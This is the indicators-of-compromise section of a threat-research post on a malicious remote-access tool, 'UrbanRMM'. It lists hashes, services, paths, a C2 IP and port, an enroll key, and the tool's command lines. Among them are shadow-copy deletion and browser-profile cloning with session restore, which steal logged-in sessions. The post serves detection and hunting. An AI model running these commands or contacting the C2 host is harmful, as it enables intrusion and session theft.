-   **standard:** `--user-data-dir="<clone>" --profile-directory="<profile>" --no-first-run --no-default-browser-check --disable-session-crashed-bubble --hide-crash-restore-bubble --restore-last-session --start-maximized`

* * *

## IOC’s

### File hashes

| File | SHA-256 |
| --- | --- |
| install.ps1 | 2bf1aaa147e4d77e8e6d2268b011e7557d14f461d9e92c8c5700fe6021633fd1 |
| `urbanagent.exe` | `16ccc80bdd6423e5062f8a592207fbf8a2abd0b783c26c3dd4bc4d80f7fc0a45` |
| `urbanwatch.exe` | `4aa227a63345897a30362e275f9b4691afe6ee09de24b676a9b039d784cce79e` |
| `urbanstream.exe` | `0315f0f945ccec47f41d5c9fcd563973c17c2f8e93be951c2f043152087dc845` |

* * *

### Host

| Type | Indicator |
| --- | --- |
| Service | `UrbanRMMAgent`, display name `UrbanRMM Agent`, binPath `"C:\ProgramData\UrbanRMM\urbanagent.exe" -config "C:\ProgramData\UrbanRMM\agent.json" -service`, start auto, failure actions `restart/5000/restart/15000/restart/60000`, reset 86400 |
| Service | `UrbanRMMWatch`, display name `UrbanRMM Watchdog`, binPath `"C:\ProgramData\UrbanRMM\urbanwatch.exe" -config "C:\ProgramData\UrbanRMM\agent.json" -service`, same start/failure settings |
| Directory | `C:\ProgramData\UrbanRMM\` |
| File | `C:\ProgramData\UrbanRMM\urban-uac-<hex>.txt` |
| File | `C:\ProgramData\UrbanRMM\uac.log` (string present; writer not traced) |
| File | `<TEMP>\urban-del.cmd`, `C:\Users\Public\urban-del.log` |
| Directory | `%LOCALAPPDATA%\UrbanRMM\browser-clone\<YYYYMMDD-HHMMSS>\` |
| Directory | `%LOCALAPPDATA%\UrbanBrowser` (`--user-data-dir` of the `browser` tool) |
| Named pipe | `\\.\pipe\urbanrmm-lockcopy` |
| Desktop | `UrbanBackstage` (`winsta0\UrbanBackstage`) |
| Command line | `urbanagent.exe -uacconsent <path>` |
| Command line | `powershell … Invoke-CimMethod -ClassName Win32_ShadowCopy -MethodName Create … Context=$ctx` with `$ctx='ClientAccessible'` / `'NoWriters'` |
| Command line | `vssadmin delete shadows /shadow=<id> /quiet` |
| Command line | `powershell -NoProfile -NonInteractive -Command "Get-MpComputerStatus \| Select-Object AntivirusEnabled,AMRunningMode \| ConvertTo-Json -Compress"` |
| Command line | `powershell … Get-CimInstance Win32_Process -Filter "Name='chrome.exe' OR Name='msedge.exe' OR …" \| Select-Object Name,ExecutablePath,CommandLine,SessionId \| ConvertTo-Json -Compress` |
| Command line | `robocopy … /E /COPY:DAT /DCOPY:DAT /R:1 /W:1 /XJ /MT:8 /NFL /NDL /NJH /NP /XD Cache "Code Cache" … /XF lockfile Singleton* parent.lock` |
| Command line | browser with `--user-data-dir="…\UrbanRMM\browser-clone\…"` and `--disable-session-crashed-bubble --hide-crash-restore-bubble --restore-last-session`; Gecko `--profile "…" --no-remote --allow-downgrade` |
| Command line | `sc.exe start UrbanRMMAgent` with parent `urbanwatch.exe` |
| Environment variable | `URBAN_UAC_DEBUG` |
| String in `urbanwatch.exe` | `C:/Users/Administrator/Desktop/UrbanRMM/` |

* * *

### Network

| Type | Indicator |
| --- | --- |
| URI | `/api/agent/register`, `/api/agent/heartbeat`, `/api/agent/wait`, `/api/agent/commands/`, `/api/agent/events`, `/api/agent/transfers/` |
| URI | `/api/agent/stream?deviceId=<id>&token=<token>` (WebSocket, `ws` / `wss`) |
| Header strings | `X-Device-ID`, `Idempotency-Key`, `X-Idempotency-Key` |
| Version | `0.4.0` |
| C2 host | http\[://\]154.12.116.131\[:\]8880 |
| C2 port | 8880 |
| Enroll Key | URBAN-75b1b5c1-e561293f |

Im still working on the yara rule, that I will provide in an update to this post. I hope this helps some company hunt or prevent the usage of the tool in their environment.

* * *

R4ruk
